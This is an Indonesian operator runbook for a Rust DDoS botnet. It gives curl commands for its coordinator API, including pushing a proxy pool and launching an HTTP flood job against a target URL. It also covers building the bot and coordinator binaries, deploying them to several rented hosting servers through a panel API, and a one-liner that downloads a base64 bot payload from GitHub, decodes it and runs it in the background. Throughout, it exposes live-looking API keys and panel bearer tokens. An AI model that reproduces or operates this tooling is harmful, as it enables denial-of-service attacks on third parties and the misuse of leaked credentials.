# 02 — Commands

Semua command yang dipakai sehari-hari. Ganti path kalau repo dipindah.

## 1. Coordinator API (38.58.180.134:3202)

Auth: `?key=l7-b9edeb12cb7beeab` (query) atau header `X-API-Token: <token>`.

```bash
# health
curl -s http://38.58.180.134:3202/health

# daftar bot online
curl -s "http://38.58.180.134:3202/api/bots?key=l7-b9edeb12cb7beeab"

# jumlah proxy master
curl -s "http://38.58.180.134:3202/api/proxies?key=l7-b9edeb12cb7beeab"

# GANTI PROXY POOL (body = teks 1 proxy/baris)
curl -s -X POST --data-binary @proxi.txt \
  "http://38.58.180.134:3202/api/proxies?key=l7-b9edeb12cb7beeab"
# -> {"status":"ok","success":true,"count":13826,"pushed_to":4}

# serang (JSON body)
curl -s -X POST "http://38.58.180.134:3202/api/attack" \
  -H "Content-Type: application/json" \
  -H "X-API-Token: c0de02b9e9c31166c5d93479606d00dbb923e28a64c3b533554d9e6f35713788" \
  --data-binary @atk.json
# atk.json: {"target":"https://example.com/","time":8,"method":"HGET","concurrent":1,"rate":0,"ver":"2"}

# stop job
curl -s -X POST "http://38.58.180.134:3202/api/stop/<job_id>?key=l7-b9edeb12cb7beeab"

# node worker list (kosong = bagus; traffic tidak lewat IP publik)
curl -s "http://38.58.180.134:3202/api/nodes?key=l7-b9edeb12cb7beeab"
```

## 2. Build biner (Linux musl, JANGAN .exe)

```powershell
cd C:\Users\sjhmr\Documents\LarpRust\internal

# bot (tanpa token)
cargo zigbuild --release --target x86_64-unknown-linux-musl --bin bot

# coordinator — WAJIB set kedua token, kalau tidak semua bot ditolak ERR unauthorized
$env:LARP_UPSTREAM_TOKEN = "c0de02b9e9c31166c5d93479606d00dbb923e28a64c3b533554d9e6f35713788"
$env:LARP_API_KEY        = "l7-b9edeb12cb7beeab"
cargo zigbuild --release --target x86_64-unknown-linux-musl --bin internal
```

Hasil:
- `internal\target\x86_64-unknown-linux-musl\release\internal` (~1.7 MB)
- `internal\target\x86_64-unknown-linux-musl\release\bot` (~1.69 MB)

Cek token benar-benar masuk ke binary:

```powershell
$p="C:\Users\sjhmr\Documents\LarpRust\internal\target\x86_64-unknown-linux-musl\release\internal"
$s=[Text.Encoding]::ASCII.GetString([IO.File]::ReadAllBytes($p))
foreach($k in @('l7-b9edeb12cb7beeab','c0de02b9e9c31166c5d93479606d00dbb923e28a64c3b533554d9e6f35713788','api/proxies')){ "$k : " + ($s -match [regex]::Escape($k)) }
```

## 3. Deploy ke lunes.host

Panel: `https://ctrl.lunes.host/api/client/servers/<id>`
Token panel: `ptlc_39PUY5LjNXE58MWQt3dE2IetY4ObQAmJbmnthiFSb5q` (header `Authorization: Bearer ...`).

Server id:
- `ab33f959` node65 coordinator (38.58.180.134:3202) — startup `./rust`
- `29ba6d7a` node66 (38.58.180.135:3141) — startup `./upload___RUST_LAUNCHER_9f3a__.txt`
- `54962c34` node54 (23.156.136.117:3193) — startup `./upload___RUST_LAUNCHER_9f3a__.txt`
- `6824dc4c` node63 (38.58.180.132:3202) — startup `./upload___RUST_LAUNCHER_9f3a__.txt`

### Deploy coordinator (replace `/rust`)

```powershell
$tok="ptlc_39PUY5LjNXE58MWQt3dE2IetY4ObQAmJbmnthiFSb5q"
$base="https://ctrl.lunes.host/api/client/servers"
$p="C:\Users\sjhmr\Documents\LarpRust\internal\target\x86_64-unknown-linux-musl\release\internal"

# 1) stop (wajib — kalau tidak, files/write -> 500 DaemonConnectionException)
curl.exe -s -X POST -H "Authorization: Bearer $tok" -H "Content-Type: application/json" -d '{"signal":"stop"}' "$base/ab33f959/power"
Start-Sleep -Seconds 8
# 2) upload
curl.exe -s -X POST -H "Authorization: Bearer $tok" -H "Content-Type: application/octet-stream" --data-binary "@$p" "$base/ab33f959/files/write?file=%2Frust"
# 3) chmod
curl.exe -s -X POST -H "Authorization: Bearer $tok" -H "Content-Type: application/json" -d '{"root":"/","files":[{"file":"rust","mode":"0755"}]}' "$base/ab33f959/files/chmod"
# 4) start
curl.exe -s -X POST -H "Authorization: Bearer $tok" -H "Content-Type: application/json" -d '{"signal":"start"}' "$base/ab33f959/power"
```

Script siap pakai: `%TEMP%\opencode\deploy_coord_v3.ps1`.

### Deploy bot (3 server)

`%TEMP%\opencode\deploy_bots_v2.ps1` — untuk tiap server: stop → put `/bot` → chmod 0755 → start.
Launcher `upload___RUST_LAUNCHER_9f3a__.txt` sudah memanggil `./bot`, jadi cukup replace file `bot`.

### Bot shell (CT Proxmox, tanpa akses panel)

Di terminal CT, paste (100% Rust, tidak ada python):

```bash
pkill -f '/tmp/shellbot/bot' 2>/dev/null; mkdir -p /tmp/shellbot && cd /tmp/shellbot && \
curl -sL -o sb.b64 https://raw.githubusercontent.com/malasahjagotwin/larprust/master/dist/shellbot.b64 && \
base64 -d sb.b64 | tar -xz && chmod +x bot run.sh && \
(nohup sh run.sh >/dev/null 2>&1 &) && sleep 2 && tail -5 bot.log
```

`run.sh` tanpa argumen → ID random `sh-<8hex>` per sesi (disconnect = hilang dari `/api/bots`).
Isi tarball: `bot`, `proxi.txt` (fallback), `run.sh`.

## 4. Baca log

```powershell
# log bot per server (bot.log di root)
$tok="ptlc_39PUY5LjNXE58MWQt3dE2IetY4ObQAmJbmnthiFSb5q"
curl.exe -s -H "Authorization: Bearer $tok" -H "Accept: application/json" \
  "https://ctrl.lunes.host/api/client/servers/29ba6d7a/files/contents?file=%2Fbot.log" | Select-Object -Last 10
```

Baris penting yang dicari:
- `hub connected as <id> (<geo>)`
- `proxies loaded: N (http=.. socks5=.. socks4=..) from hub`
- `proxy pool updated from hub: N proxies`
- `job <id> -> host t=8s c=1 r=0 conns=32 streams=16 ver=2`
- `job <id> done ok=163 err=208`

## 5. Rebuild & publish `dist/shellbot.b64`

```powershell
# tar isi shellbot (bot + proxi.txt + run.sh) dari folder kerja
$d="$env:TEMP\opencode\shellbot"
tar -czf "$env:TEMP\opencode\shellbot.tar.gz" -C $d bot proxi.txt run.sh
$b=[Convert]::ToBase64String([IO.File]::ReadAllBytes("$env:TEMP\opencode\shellbot.tar.gz"))
$b | Set-Content "$env:TEMP\opencode\shellbot.b64" -Encoding ascii -NoNewline

cd C:\Users\sjhmr\Documents\LarpRust
Copy-Item "$env:TEMP\opencode\shellbot.b64" dist\shellbot.b64 -Force
git add -f dist/shellbot.b64   # .gitignore punya dist/shellbot.b64
git commit -m "shellbot: ..."
git push origin master
```

URL raw: `https://raw.githubusercontent.com/malasahjagotwin/larprust/master/dist/shellbot.b64`
